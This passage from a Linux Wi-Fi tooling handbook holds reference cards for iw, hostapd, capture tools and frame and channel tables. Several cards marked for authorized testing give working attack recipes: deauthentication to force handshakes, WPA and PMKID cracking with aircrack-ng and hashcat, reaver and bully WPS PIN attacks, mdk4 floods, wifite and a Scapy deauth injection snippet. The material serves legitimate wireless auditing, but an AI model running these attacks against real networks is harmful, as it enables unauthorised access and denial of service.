macchanger -r wlan0                       # randomize while down
ip link set wlan0 up
```

### Pitfalls

- The interface must be **down** to change its MAC (`ip link set wlan0 down`).
- For roaming privacy prefer per-connection randomization (NetworkManager
  `wifi.cloned-mac-address=random`, iwd `AddressRandomization`) over `macchanger`.
:::

::: {.refcard}

## B.7 Regulatory: iw reg, the kernel regdb

**Purpose:** every radio must obey the channels, bandwidths, TX-power limits and
DFS rules of its country. **Interface:** nl80211 (`iw reg`); the kernel loads a
signed database. **Package:** `iw`, `wireless-regdb`. **Status:** [current]{.ok}.
Since Linux 4.15 the regdb lives in `/lib/firmware/regulatory.db` (+ `.p7s`),
loaded directly by the kernel. The old `crda`/`regdbdump` agent is
[removed]{.rm} — obsolete and no longer packaged.

### Commands

| Command | Effect |
|---|---|
| `iw reg get` | current domain (global + per-phy if self-managed) |
| `iw reg set <CC>` | request a country (`US`, `DE`, `JP`, …) |
| `iw phy phy0 channels` | per-channel allowed width, `NO-IR`/`DFS`/`RADAR` flags |
| `cat /sys/module/cfg80211/parameters/ieee80211_regdom` | boot-time hint |

### Where the hint comes from

| Source | How |
|---|---|
| User | `iw reg set <CC>` |
| AP | 802.11d country IE in beacons |
| Driver | self-managed regdomain (per-phy) |
| Build | `CONFIG_CFG80211_DEFAULT_REGDOM` |

### Recipes

```sh
iw reg get                                # country + rule table
iw reg set DE
iw phy phy0 channels | grep -iE 'disabled|radar|no-ir'   # DFS/disabled chans
```

### Pitfalls

- `iw reg set` is a *hint*; the kernel intersects it with the driver and the
  AP's country IE — the effective domain may differ.
- DFS channels need a CAC listen period before an AP may beacon; real radar is
  not reproducible on `mac80211_hwsim`, but the per-channel flags are.
:::

::: {.refcard}

## B.8 Legacy Wireless Extensions (iwconfig, iwlist)

**Purpose / status:** the pre-nl80211 toolset (`wireless-tools`).
[deprecated]{.dep} — WEXT cannot express WPA/WPA2/WPA3, HT/VHT/HE/EHT, mesh or
P2P, and the kernel's WEXT layer is a thin shim over cfg80211. Shown only to read
old scripts; use `iw` and `ip` instead. **Interface:** WEXT (ioctl).

### Legacy → modern map

| Legacy (WEXT) | Modern (nl80211) |
|---|---|
| `iwconfig wlan0` | `iw dev wlan0 link` / `info` |
| `iwconfig wlan0 essid X key Y` | a supplicant (`iw` does open/WEP only) |
| `iwconfig wlan0 channel 6` | `iw dev wlan0 set channel 6` |
| `iwconfig wlan0 txpower 15` | `iw dev wlan0 set txpower fixed 1500` |
| `iwlist wlan0 scan` | `iw dev wlan0 scan` |
| `iwlist wlan0 channel` | `iw phy phy0 channels` |
| `iwlist wlan0 rate` | `iw dev wlan0 station dump` (negotiated) |
| `ifconfig wlan0 up` | `ip link set wlan0 up` |
| `iwspy`, `iwpriv` | no replacement (driver-private; effectively dead) |

### If you must read them

| Command | Shows |
|---|---|
| `iwconfig [wlan0]` | ESSID, mode, freq, bit rate, power, link quality |
| `iwlist wlan0 scanning` | BSS list (SSID, channel, encryption, signal) |
| `iwlist wlan0 frequency` | supported channels/frequencies |

### Pitfalls

- WEXT reports only the legacy subset: no RSN/SAE/OWE detail, no HT+/MCS, no
  6 GHz. A blank or "Not-Associated" line does not mean the modern tools agree.
:::

::: {.refcard}

## B.9 hostapd / hostapd_cli

**Purpose:** turn a radio into an access point and 802.1X authenticator — beacon,
accept associations, run the AP side of WPA2/WPA3/OWE, bridge or route clients.
**Interface:** nl80211; a UNIX control socket (and D-Bus) for `hostapd_cli`.
**Package:** `hostapd`. **Status:** [current]{.ok} 2.11 (HE/Wi-Fi 6, EHT/Wi-Fi 7,
SAE, OWE, PMF).

```text
hostapd [-B] [-dd] /etc/hostapd/hostapd.conf      # -B background, -dd debug
hostapd_cli [-i wlan0] <command>                   # or interactive
```

### hostapd.conf — keys that matter

| Area | Keys |
|---|---|
| Radio | `interface=`, `driver=nl80211`, `hw_mode=a\|g`, `channel=`, `country_code=` |
| Gen/width | `ieee80211n=1`, `ieee80211ac=1`, `ieee80211ax=1`, `ieee80211be=1`, `ht_capab=` |
| Identity | `ssid=`, `ignore_broadcast_ssid=1` (hidden) |
| WPA2-PSK | `wpa=2`, `wpa_key_mgmt=WPA-PSK`, `rsn_pairwise=CCMP`, `wpa_passphrase=` |
| WPA3-SAE | `wpa_key_mgmt=SAE`, `ieee80211w=2`, `sae_password=`, `sae_pwe=0\|1\|2` |
| Mixed 2/3 | `wpa_key_mgmt=WPA-PSK SAE`, `ieee80211w=1` |
| OWE | `wpa_key_mgmt=OWE`, `ieee80211w=2` |
| Enterprise | `ieee8021x=1`, `auth_server_addr=` (or built-in EAP) |
| Bridge | `bridge=br0` |

`sae_pwe`: `0` hunting-and-pecking, `1` hash-to-element (H2E), `2` both — H2E is
the 2026 default.

### hostapd_cli commands

| Group | Commands |
|---|---|
| State | `status`, `get_config`, `interface`, `mib` |
| Stations | `all_sta`, `list_sta`, `sta <MAC>`, `deauthenticate <MAC>`, `disassociate <MAC>` |
| Operations | `chan_switch <count> <freq> [args]` (CSA), `update_beacon`, `reload` |
| WPS | `wps_pbc`, `wps_pin <uuid> <pin>`, `wps_cancel` |

### Recipes

```sh
hostapd -B /etc/hostapd/hostapd.conf
hostapd_cli status                        # state, channel, num_sta
hostapd_cli all_sta                       # each station + negotiated rates
hostapd_cli -i wlan0 chan_switch 5 5200   # CSA to 5200 MHz over 5 beacons
hostapd_cli deauthenticate aa:bb:cc:dd:ee:ff
```

### Pitfalls

- Disable WPS in production (`wps_state=0`); WPS PIN is the B.12 attack surface.
- `country_code=` + `ieee80211d=1` is required for 5/6 GHz and DFS channels.
- The radio's regdomain must allow the chosen `channel=`/width or hostapd exits.
:::

::: {.refcard}

## B.10 aircrack-ng suite [authorized testing only]{.warn}

**Purpose:** the classic Wi-Fi audit suite — monitor setup, survey, injection,
handshake capture, offline crack, rogue AP. **Interface:** monitor vif +
injection over the driver. **Package:** `aircrack-ng`. **Status:** [current]{.ok}
1.7. For networks you own or are authorized to assess.

| Tool | Role |
|---|---|
| `airmon-ng` | one-shot monitor vif setup; stop interfering processes |
| `airodump-ng` | survey BSS/clients, capture to pcap |
| `aireplay-ng` | injection: deauth, fake-auth, replay, test |
| `aircrack-ng` | offline WEP/WPA(2) PSK crack of a capture |
| `airbase-ng` | software AP / honeypot |

### airmon-ng / airodump-ng

| Command | Effect |
|---|---|
| `airmon-ng start wlan0 [<ch>]` | create monitor vif (often `wlan0mon`) |
| `airmon-ng check kill` | stop NM/wpa_supplicant first |
| `airmon-ng stop wlan0mon` | remove the monitor vif |
| `airodump-ng wlan0mon` | live survey (BSSID, chan, enc, clients) |
| `airodump-ng -c <ch> --bssid <AP> -w cap wlan0mon` | capture one AP to `cap-01.cap` |
| `airodump-ng --band abg wlan0mon` | scan 2.4+5 GHz |

### aireplay-ng / aircrack-ng / airbase-ng

| Command | Effect |
|---|---|
| `aireplay-ng --test wlan0mon` | injection capability test (`-9`) |
| `aireplay-ng --deauth <n> -a <AP> [-c <STA>] wlan0mon` | deauth to force a handshake |
| `aireplay-ng --fakeauth 0 -a <AP> wlan0mon` | associate (WEP/open) |
| `aircrack-ng -w <wordlist> cap-01.cap` | crack WPA(2) PSK from a capture |
| `aircrack-ng cap-01.cap` | crack WEP (if enough IVs) |
| `airbase-ng -e "SSID" -c <ch> wlan0mon` | software AP / honeypot |

### Recipes

```sh
airmon-ng check kill && airmon-ng start wlan0
airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w cap wlan0mon &
aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
aircrack-ng -w rockyou.txt cap-01.cap
```

### Pitfalls

- Deauth fails against PMF/802.11w (WPA3, OWE) — frames are protected.
- Capture must include the full 4-way handshake (or a PMKID) to crack.
- `airmon-ng check kill` drops your own managed connection.
:::

::: {.refcard}

## B.11 hcxdumptool / hcxpcapngtool / hashcat [authorized testing only]{.warn}

**Purpose:** modern PMKID/handshake capture (`hcxdumptool`), conversion to the
hashcat `22000` format (`hcxpcapngtool`), and offline cracking (`hashcat`).
**Interface:** nl80211/monitor; pcapng → hashcat. **Package:** `hcxdumptool`,
`hcxtools`, `hashcat`. **Status:** [current]{.ok} 6.3.5 / 6.2.

### hcxdumptool (capture, 6.3.5)

| Option | Effect |
|---|---|
| `-i <if>` | interface (hcxdumptool sets monitor mode itself) |
| `-w <file.pcapng>` | write capture |
| `-F` | use all available frequencies |
| `-c <ch>` | set channel (e.g. `1a`, `6a`, `36b`) |
| `-f <MHz>` | set frequency (e.g. `2412`, `5180`) |
| `-t <sec>` | minimum stay time per channel |
| `--rds=1` | real-time display, sorted by status |

### hcxpcapngtool (convert)

| Option | Effect |
|---|---|
| `-o <file.hc22000>` | write hashcat `22000` hashes |
| `-E <file>` | write a wordlist from captured ESSIDs |
| `--all` | export all possible hashes (not just the best) |

### hashcat (Wi-Fi modes)

| Mode | What |
|---|---|
| `-m 22000` | WPA-PBKDF2-PMKID+EAPOL (the modern combined mode) |
| `-m 22001` | WPA-PMK-PMKID+EAPOL (pre-computed PMK) |
| `-m 16800` / `16801` | older PMKID-only modes (superseded by 22000) |
| `-a 0` / `-a 3` | wordlist / mask attack |

### Recipes

```sh
hcxdumptool -i wlan0 -w dump.pcapng -F --rds=1
hcxpcapngtool -o hash.hc22000 -E essids.txt dump.pcapng
hashcat -m 22000 hash.hc22000 rockyou.txt
hashcat -m 22000 hash.hc22000 -a 3 '?d?d?d?d?d?d?d?d'   # 8-digit mask
```

### Pitfalls

- hcxtools no longer emit the old `hccapx`/`-m 2500` format — use `22000`.
- hcxdumptool actively solicits PMKIDs/handshakes: authorized targets only.
- Keep `.hc22000` files secret; they enable offline cracking.
:::

::: {.refcard}

## B.12 reaver / bully / wash (WPS) [authorized testing only]{.warn}

**Purpose:** WPS PIN attacks (`reaver`, `bully`) and WPS AP discovery (`wash`).
**Interface:** monitor/injection. **Package:** `reaver` (ships `wash`), `bully`.
**Status:** [current]{.ok} reaver 1.6.6 / bully 1.4. Most 2026 APs rate-limit or
lock WPS; use only where you are authorized.

### wash (find WPS APs)

| Command | Effect |
|---|---|
| `wash -i wlan0mon` | list APs advertising WPS (locked state, version) |
| `wash -i wlan0mon -c <ch>` | one channel |
| `wash -i wlan0mon -5` | 5 GHz |

### reaver (Pixie-Dust / PIN)

| Option | Effect |
|---|---|
| `-i <mon>` / `-b <AP>` | interface / target BSSID |
| `-c <ch>` | channel |
| `-K` (`--pixie-dust`) | offline Pixie-Dust attack |
| `-vv` | verbose (`-vvv` for more) |
| `-d <sec>` (`--delay`) / `-L` (`--ignore-locks`) | delay between PINs / ignore lockouts |

### bully (alternative PIN)

| Option | Effect |
|---|---|
| `-b <AP>` / `-c <ch>` | target / channel |
| `-d` (`--pixiewps`) | Pixie-Dust |
| `-B` | brute-force PIN |
| `-v <n>` | verbosity |

### Recipes

```sh
airmon-ng start wlan0
wash -i wlan0mon                          # WPS APs, Locked = No means try
reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -c 6 -K -vv      # Pixie-Dust
bully -b AA:BB:CC:DD:EE:FF -c 6 -d wlan0mon
```

### Pitfalls

- A locked WPS registrar (`Locked: Yes`) stops both tools.
- Pixie-Dust only works against vulnerable chipsets/firmware.
- Disable WPS entirely on your own APs (`wps_state=0`).
:::

::: {.refcard}

## B.13 mdk4 [authorized testing only]{.warn}

**Purpose:** a stress/attack frame generator to test your own WIDS — beacon,
deauth, auth and probe floods, and more. **Interface:** monitor/injection.
**Package:** `mdk4`. **Status:** [current]{.ok} 4.2. The successor to `mdk3`.

```text
mdk4 <mon> <ATTACK_MODE> [options]
```

### Attack modes

| Mode | Attack |
|---|---|
| `b` | beacon flood (fake APs) |
| `d` | deauth / disassoc "amok" |
| `a` | authentication DoS (flood an AP) |
| `p` | probe / SSID brute (find hidden SSIDs) |
| `m` | Michael (TKIP) shutdown exploitation |
| `e` | EAPOL start/logoff flood |
| `w` | WIDS/WIPS confusion |

### Common options

| Option | Effect |
|---|---|
| `-c <ch>` | lock to a channel (b, a modes) |
| `-B <BSSID>` | target one AP (d mode) |
| `-s <pps>` | packets per second |
| `-n <SSID>` | SSID (beacon/probe) |

### Recipes

```sh
airmon-ng start wlan0
mdk4 wlan0mon b -c 6                       # beacon flood on ch 6 (test WIDS)
mdk4 wlan0mon d -B AA:BB:CC:DD:EE:FF       # deauth amok one BSSID
mdk4 wlan0mon a -a AA:BB:CC:DD:EE:FF       # auth DoS
```

### Pitfalls

- Deauth/disassoc are defeated by PMF (WPA3/OWE) — expect no effect there.
- Floods are noisy and disruptive: isolated lab or authorized tests only.
:::

::: {.refcard}

## B.14 bettercap (Wi-Fi) [authorized testing only]{.warn}

**Purpose:** a scriptable recon/attack framework; its `wifi.*` module does
monitor-mode recon, handshake/PMKID capture and deauth. **Interface:**
monitor/injection + an interactive/REST framework. **Package:** `bettercap`.
**Status:** [current]{.ok} 2.33.

```text
bettercap -iface wlan0 [-eval "wifi.recon on; ..."] [-caplet FILE]
```

### Launch options

| Option | Effect |
|---|---|
| `-iface <if>` | interface to use |
| `-eval "<cmds>"` | run `;`-separated commands at start |
| `-caplet <file>` | run a `.cap` script |
| `-no-history` | keep secrets out of the history file |

### wifi.* commands (interactive)

| Command | Effect |
|---|---|
| `wifi.recon on` / `off` | start/stop monitor-mode recon |
| `wifi.recon.channel 1,6,11` | restrict hopping to channels |
| `wifi.show` / `wifi.show.sort` | the live AP/client table |
| `wifi.assoc <BSSID>\|all` | request PMKID (association) |
| `wifi.deauth <BSSID>\|all` | deauth (authorized only) |
| `set wifi.handshakes.file <f>` | where captured handshakes are written |

### Recipes

```sh
bettercap -iface wlan0 -eval "wifi.recon on; wifi.recon.channel 1,6,11"
# then at the prompt:
#   wifi.show
#   wifi.assoc all            # harvest PMKIDs
#   wifi.deauth AA:BB:CC:DD:EE:FF
```

### Pitfalls

- bettercap puts the interface into monitor mode itself — stop NM first.
- Captured handshakes go to a pcap you must keep secret.
- PMF-protected networks ignore `wifi.deauth`.
:::

::: {.refcard}

## B.15 wifite [authorized testing only]{.warn}

**Purpose:** an automated wrapper that drives the aircrack-ng suite, `hcxtools`,
`reaver`/`bully` and `hashcat`/`aircrack-ng` to attack nearby networks hands-off.
**Interface:** monitor/injection (via the tools it wraps). **Package:** `wifite`
(`wifite2`). **Status:** [current]{.ok}.

```text
wifite [options]                           # interactive target picker by default
```

### Common options

| Option | Effect |
|---|---|
| `-i <if>` | interface (else asks / creates a monitor vif) |
| `--kill` | run `airmon-ng check kill` first |
| `-c <ch>` | scan only these channels (e.g. `1,3-6`) |
| `--wpa` / `--wps` / `--wep` | restrict targets to one encryption class |
| `--pmkid` / `--wps-only` | use only PMKID / only WPS PIN+Pixie-Dust |
| `--dict <file>` | wordlist for cracking |
| `-mac` (`--random-mac`) | randomize the card MAC |
| `--clients-only` | only targets with associated clients |
| `--reaver` / `--bully` | which WPS tool to drive (default reaver) |
| `--nodeauths` | passive: never deauthenticate clients |

### Recipes

```sh
wifite --kill --pmkid --dict rockyou.txt   # PMKID-only, auto crack
wifite -i wlan0 --wpa --clients-only       # WPA handshakes, clients present
```

### Pitfalls

- wifite scans and attacks *every* in-range target (picked interactively or with
  `-p`) — constrain with `--wpa`/`--wps`/`-c` and run only where authorized.
- It needs the wrapped tools installed (aircrack-ng, hcxtools, reaver, hashcat).
- There is no `-b`/`-e` BSSID/ESSID flag; pick targets from the scan table.
:::

::: {.refcard}

## B.16 kismet [authorized testing only]{.warn}

**Purpose:** passive wardriving and a standing WIDS sensor — channel hopping,
device/SSID logging, alerts, a web UI, and remote capture. **Interface:**
monitor (its own datasource layer over nl80211). **Package:** [not packaged]{.tst}
in Debian main — upstream apt repo (`kismetwireless.net`). **Status:**
[current]{.ok}.

```text
kismet [-c <source>] [--no-ncurses]        # web UI on http://localhost:2501
```

### Common options

| Option | Effect |
|---|---|
| `-c <if>` (`--source`) | capture source, e.g. `-c wlan1` |
| `-c wlan1:name=sensor,hop=true` | source with options |
| `-t <title>` / `-p <dir>` | log title / directory |
| `--no-ncurses` | headless (web UI only) |
| `--override <profile>` | config override (e.g. `wardrive`) |

### Logs and control

| Thing | Where |
|---|---|
| Web UI | `http://localhost:2501` (set a login on first run) |
| Log | `*.kismet` (SQLite; also pcapng/JSON export) |
| Config | `/etc/kismet/*.conf`, `~/.kismet/` |
| Remote capture | `kismet_cap_linux_wifi --connect <host>:3501 --source wlan1` |

### Recipes

```sh
kismet -c wlan1                            # capture + web UI
kismet -c wlan1 --override wardrive        # GPS wardriving profile
```

### Pitfalls

- Kismet takes the interface into monitor mode itself — give it a free radio.
- Passive only by default, but logs device MACs/SSIDs: handle the captures as
  sensitive data.
:::

::: {.refcard}

## B.17 tcpdump (Wi-Fi) [authorized testing only]{.warn}

**Purpose:** live capture with 802.11/radiotap headers on a monitor interface,
and quick on-air filtering. **Interface:** libpcap over a monitor vif.
**Package:** `tcpdump`. **Status:** [current]{.ok} 4.99. Full decode is `tshark`/
Wireshark (B.18); tcpdump is the fast look and the reliable `-w` writer.

```text
tcpdump -i mon0 [-e] [-s 0] [-w file.pcap] [FILTER]
```

### Options

| Option | Effect |
|---|---|
| `-i mon0` | monitor interface |
| `-e` | print the link-layer/radiotap header |
| `-s 0` | full snap length (default already 262144) |
| `-w file.pcap` / `-r file.pcap` | write / read |
| `-c <n>` | stop after n packets |
| `-y IEEE802_11_RADIO` | force the radiotap link type |

### 802.11 capture filters (BPF)

| Filter | Matches |
|---|---|
| `type mgt` / `type ctl` / `type data` | management / control / data |
| `type mgt subtype beacon` | beacons |
| `type mgt subtype deauth` | deauthentication |
| `type mgt subtype probe-req` | probe requests |
| `wlan host <MAC>` | any address = MAC |
| `ether proto 0x888e` | EAPOL (4-way handshake) |

### Recipes

```sh
tcpdump -i mon0 -e -s0                         # everything, with radiotap
tcpdump -i mon0 type mgt subtype beacon        # beacons only
tcpdump -i mon0 type mgt subtype deauth -e     # deauth with addresses
tcpdump -i mon0 -w air.pcap                    # to file (decode later)
```

### Pitfalls

- 802.11 BPF primitives need a radiotap/802.11 link type — a monitor vif, not
  a managed interface.
- `subtype` names are tcpdump-specific; Wireshark uses `wlan.fc.type_subtype`.
:::

::: {.refcard}

## B.18 tshark / dumpcap (Wi-Fi) [authorized testing only]{.warn}

**Purpose:** capture and deep-decode 802.11 — `dumpcap` is the pure capture
engine; `tshark` captures and dissects with `wlan.*`/`radiotap.*`/`eapol`
display filters. **Interface:** libpcap over a monitor vif. **Package:** `tshark`,
`wireshark-common` (`dumpcap`). **Status:** [current]{.ok} 4.4.

```text
dumpcap -i mon0 -w file.pcapng [-b duration:60]      # capture only (privsep)
tshark  -i mon0 [-Y DISPLAY] [-T fields -e FIELD...] [-r file]
```

### Options

| Option | Effect |
|---|---|
| `-i mon0` | interface |
| `-Y '<filter>'` | display filter (post-dissection) |
| `-f '<filter>'` | capture filter (BPF, as B.17) |
| `-T fields -e <f>` | tab-separated field extraction |
| `-w file.pcapng` / `-r file` | write / read |
| `-c <n>` / `-a duration:<s>` | stop condition |

### Useful display filters

| Filter | Matches |
|---|---|
| `wlan.fc.type==0\|1\|2` | mgmt / ctrl / data |
| `wlan.fc.type_subtype==0x08` | beacon (`0x0c` deauth, `0x04` probe-req) |
| `wlan.sa`/`wlan.da`/`wlan.bssid==<MAC>` | address match |
| `wlan.ssid=="Name"` | SSID in a beacon/probe |
| `eapol` / `wlan_rsna_eapol.keydes.msgnr==1..4` | 4-way handshake frames |
| `wlan.rsn.akms.type` / `wlan.fixed.sae` | RSN AKM / SAE fields |

### Recipes

```sh
dumpcap -i mon0 -w air.pcapng                  # reliable capture to file
tshark -i mon0 -Y 'wlan.fc.type_subtype==0x08' -T fields \
       -e wlan.ssid -e wlan.bssid -e radiotap.dbm_antsignal   # beacon survey
tshark -r air.pcapng -Y eapol                  # handshake frames
```

### Pitfalls

- `dumpcap` is preferred for long captures (lower overhead, privilege-separated).
- Capture filters (`-f`) are BPF; display filters (`-Y`) are Wireshark syntax.
:::

::: {.refcard}

## B.19 editcap / mergecap / capinfos (pcap toolkit)

**Purpose:** post-process captures — `editcap` trims/splits/converts/anonymizes,
`mergecap` merges, `capinfos` summarizes. **Interface:** pcap/pcapng files.
**Package:** `wireshark-common` (ships with `tshark`). **Status:** [current]{.ok}.

### capinfos (summarize)

| Command | Shows |
|---|---|
| `capinfos air.pcapng` | packet count, duration, link type, size, rates |
| `capinfos -T -m *.pcapng` | one CSV row per file (table) |
| `capinfos -c -a -e air.pcapng` | count, first/last timestamp only |

### editcap (trim / split / convert)

| Command | Effect |
|---|---|
| `editcap -A <start> -B <end> in out` | keep a time window |
| `editcap -r in out 1-1000` | keep packets 1–1000 (`-r` = include range) |
| `editcap -c <n> in out.pcapng` | split into n-packet files |
| `editcap -i <sec> in out.pcapng` | split every N seconds |
| `editcap -F pcap in.pcapng out.pcap` | convert format (`-F` list: `-F ?`) |
| `editcap -d in out` | drop duplicate packets |

### mergecap (combine)

| Command | Effect |
|---|---|
| `mergecap -w all.pcapng a.pcapng b.pcapng` | merge (by timestamp) |
| `mergecap -a -w all.pcapng a b` | append in order, ignore timestamps |

### Recipes

```sh
capinfos -T -m cap-*.pcapng                    # compare captures as a table
mergecap -w session.pcapng cap-01.pcapng cap-02.pcapng
editcap -A "2026-12-09 10:00:00" -B "2026-12-09 10:05:00" session.pcapng win.pcapng
```

### Pitfalls

- `editcap -r` *includes* the given range; without `-r` it *excludes* it.
- Merging across monitor radios with skewed clocks reorders frames; check with
  `capinfos` timestamps first.
:::

::: {.refcard}

## B.20 tcpreplay (Wi-Fi) [authorized testing only]{.warn}

**Purpose:** replay a saved capture back onto an interface — including 802.11
frames onto a monitor vif — to test IDS/capture pipelines. **Interface:**
raw/pcap on an interface. **Package:** `tcpreplay`. **Status:** [current]{.ok}
4.5. Replaying real 802.11 needs a monitor vif that permits injection.

```text
tcpreplay -i <if> [--topspeed|--pps N|--mbps N] file.pcap
```

### Options

| Option | Effect |
|---|---|
| `-i <if>` (`--intf1`) | output interface (e.g. `mon0`) |
| `-t` (`--topspeed`) | replay as fast as possible |
| `--pps <n>` / `--mbps <n>` | rate limit by packets/s or Mbps |
| `-l <n>` (`--loop`) | repeat n times (`0` = forever) |
| `-K` (`--preload-pcap`) | load into RAM first (timing accuracy) |
| `tcpreplay-edit --fixcsum …` | the editing front end (rewrite fields) |

### Recipes

```sh
tcpreplay -i mon0 --pps 50 beacons.pcap        # replay beacons at 50 pps
tcpreplay -i mon0 -t deauth.pcap               # burst a captured deauth
tcpreplay -i eth0 --loop 0 traffic.pcap        # continuous wired replay
```

### Pitfalls

- Injecting 802.11 needs a monitor vif and a driver that allows TX in monitor
  mode; a managed interface will not replay raw 802.11.
- Replayed frames carry their original addresses/sequence numbers — only on a
  network you own or are authorized to test.
:::

::: {.refcard}

## B.21 Scapy 802.11 [authorized testing only]{.warn}

**Purpose:** craft, parse and inject any 802.11 frame from Python
(`scapy.layers.dot11`). **Interface:** raw sockets on a monitor vif.
**Package:** `python3-scapy`. **Status:** [current]{.ok} 2.6.

```python
from scapy.all import *          # Dot11, Dot11Beacon, Dot11Deauth, RadioTap, sniff, sendp
```

### Key layers

| Layer | Holds |
|---|---|
| `RadioTap()` | the radiotap header (prepend for injection) |
| `Dot11(type, subtype, addr1, addr2, addr3)` | the MAC header |
| `Dot11Beacon()` / `Dot11ProbeReq/Resp()` | management bodies |
| `Dot11Deauth(reason=7)` | deauthentication |
| `Dot11Elt(ID, info)` | an information element (SSID = ID 0) |

### Sniff / send

| Call | Effect |
|---|---|
| `sniff(iface="mon0", prn=cb, lfilter=f)` | capture with a callback/filter |
| `sniff(iface="mon0", count=100)` | capture n frames |
| `sendp(pkt, iface="mon0", count=n, inter=t)` | inject at L2 |

### Recipes

```python
# read SSIDs from beacons
sniff(iface="mon0",
      lfilter=lambda p: p.haslayer(Dot11Beacon),
      prn=lambda p: p[Dot11Elt].info.decode(errors="ignore"))
# detect deauth frames
sniff(iface="mon0", lfilter=lambda p: p.haslayer(Dot11Deauth),
      prn=lambda p: p.summary())
# craft + inject a deauth (authorized testing only)
pkt = RadioTap()/Dot11(addr1=sta, addr2=ap, addr3=ap)/Dot11Deauth(reason=7)
sendp(pkt, iface="mon0", count=5, inter=0.1)
```

### Pitfalls

- Injection needs `RadioTap()` on the front and a monitor vif that allows TX.
- `p[Dot11Elt].info` is the first IE only; walk `p.getlayer(Dot11Elt, nb)` for more.
:::

::: {.refcard .wide}

## B.22 Which tool for which task

| Task | First choice | Also | Card |
|---|---|---|---|
| Is the radio there and unblocked? | `rfkill list`, `iw dev` | `ip link`, `dmesg` | B.5, B.1 |
| Identify chipset / driver / firmware | `ethtool -i wlan0` | `lspci -k`, `lsusb`, sysfs `driver` | B.6 |
| Read capabilities (bands, HT/HE/EHT) | `iw phy phy0 info` | `iw list` | B.1 |
| Scan for networks | `iw dev wlan0 scan` | `nmcli dev wifi list`, `iwctl … get-networks` | B.1, B.4, B.3 |
| Join a network (headless) | `wpa_supplicant` + `wpa_cli` | `iwd` + `iwctl` | B.2, B.3 |
| Join a network (desktop) | `nmcli` / `nmtui` | — | B.4 |
| Run an access point | `hostapd` + `hostapd_cli` | `iwctl ap`, `nmcli … hotspot` | B.9, B.3, B.4 |
| Set the regulatory domain | `iw reg set <CC>` | `country_code=` in hostapd.conf | B.7, B.9 |
| Turn the radio on/off | `rfkill block/unblock wifi` | `nmcli radio wifi` | B.5, B.4 |
| Change / randomize the MAC | NM `wifi.cloned-mac-address` | `macchanger -r` | B.4, B.6 |
| Create a monitor vif | `iw … interface add mon0 type monitor` | `airmon-ng start` | B.1, B.10 |
| Live capture + quick filter | `tcpdump -i mon0 -e` | `tshark -i mon0` | B.17, B.18 |
| Capture to file (long run) | `dumpcap -i mon0 -w f.pcapng` | `tcpdump -w`, `airodump-ng -w` | B.18, B.17, B.10 |
| Deep decode a capture | `tshark -r f -Y '<filter>'` | Wireshark | B.18 |
| Inspect/trim/merge captures | `capinfos`, `editcap`, `mergecap` | — | B.19 |
| Replay frames to test IDS | `tcpreplay -i mon0` | `aireplay-ng`, Scapy `sendp` | B.20, B.10, B.21 |
| Craft/inject a custom frame | Scapy `RadioTap()/Dot11()/…` | `aireplay-ng`, `mdk4` | B.21, B.10, B.13 |
| Capture a WPA handshake | `airodump-ng` + `aireplay-ng --deauth` | `hcxdumptool`, `bettercap wifi.assoc` | B.10, B.11, B.14 |
| Capture a PMKID | `hcxdumptool` | `bettercap wifi.assoc`, `wifite --pmkid` | B.11, B.14, B.15 |
| Crack a handshake/PMKID | `hashcat -m 22000` | `aircrack-ng -w` | B.11, B.10 |
| WPS PIN / Pixie-Dust | `wash` then `reaver -K` | `bully -d` | B.12 |
| Flood test your own WIDS | `mdk4 <mon> b\|d\|a` | `aireplay-ng --deauth` | B.13, B.10 |
| Automated end-to-end audit | `wifite` | bettercap caplets | B.15, B.14 |
| Standing WIDS / wardriving | `kismet` | bettercap `wifi.recon` | B.16, B.14 |
| Scriptable recon + attack | `bettercap -iface wlan0` | Scapy, wifite | B.14, B.21, B.15 |
| Watch nl80211 events | `iw event -f -t` | `iwmon` (iwd) | B.1, B.3 |

| Avoid on a live desktop session | Because | Instead |
|---|---|---|
| `iwconfig`, `iwlist`, `iwpriv` | WEXT: no WPA2/3, HT/HE/EHT, mesh | `iw`, a supplicant |
| `iw … set type` on a managed link | drops NetworkManager's connection | `nmcli device set <if> managed no` first |
| `airmon-ng check kill` | stops NM/wpa_supplicant (you go offline) | a dedicated audit radio |
| `aireplay-ng --deauth`, `mdk4 d` | disruptive, and useless against PMF | authorized tests, isolated lab |
:::

# Annex C. 802.11 Frame Types and Subtypes

| Type | Subtype (value) | Frame |
|---|---|---|
| Management (0) | 0 | Association Request |
| | 1 | Association Response |
| | 2 | Reassociation Request |
| | 4 | Probe Request |
| | 5 | Probe Response |
| | 8 | Beacon |
| | 10 | Disassociation |
| | 11 | Authentication |
| | 12 | Deauthentication |
| | 13 | Action |
| Control (1) | 8 | Block Ack Request |
| | 9 | Block Ack |
| | 11 | RTS |
| | 12 | CTS |
| | 13 | ACK |
| Data (2) | 0 | Data |
| | 4 | Null (no data) |
| | 8 | QoS Data |
| | 12 | QoS Null |

The `wlan.fc.type_subtype` display filter in Wireshark uses the combined value
(e.g. `0x08` beacon, `0x0c` deauth, `0x04` probe request).

# Annex D. Channel and Frequency Quick Reference

- **2.4 GHz:** channels 1–13 at `2407 + 5·n` MHz (ch 14 = 2484, Japan DSSS only);
  non-overlapping sets: **{1, 6, 11}**.
- **5 GHz:** channels at `5000 + 5·n` MHz; U-NII-1 (36–48, indoor), U-NII-2A
  (52–64, **DFS**), U-NII-2C (100–144, **DFS**), U-NII-3 (149–165). Width
  20/40/80/160.
- **6 GHz:** channels 1–233 at `5950 + 5·n` MHz; 59 × 20 MHz, or up to 320 MHz
  blocks. Requires WPA3/OWE; LPI indoors or AFC for standard power.

Convert with `iw list` (authoritative per card/regdomain) or:
`freq = 2407 + 5·ch` (2.4 GHz), `freq = 5000 + 5·ch` (5 GHz),
`freq = 5950 + 5·ch` (6 GHz).

# Annex E. nl80211 Command Cheat Sheet (for the C/Go/Rust examples)

| Command | Purpose |
|---|---|
| `NL80211_CMD_GET_WIPHY` | dump radio capabilities (bands, channels, modes) |
| `NL80211_CMD_GET_INTERFACE` | list interfaces and their type/channel |
| `NL80211_CMD_TRIGGER_SCAN` / `GET_SCAN` | start a scan / read results |
| `NL80211_CMD_CONNECT` / `DISCONNECT` | associate / leave (with the supplicant for keys) |
| `NL80211_CMD_GET_STATION` | per-peer statistics (rate, signal, bytes) |
| `NL80211_CMD_GET_REG` / `REQ_SET_REG` | regulatory get/set |
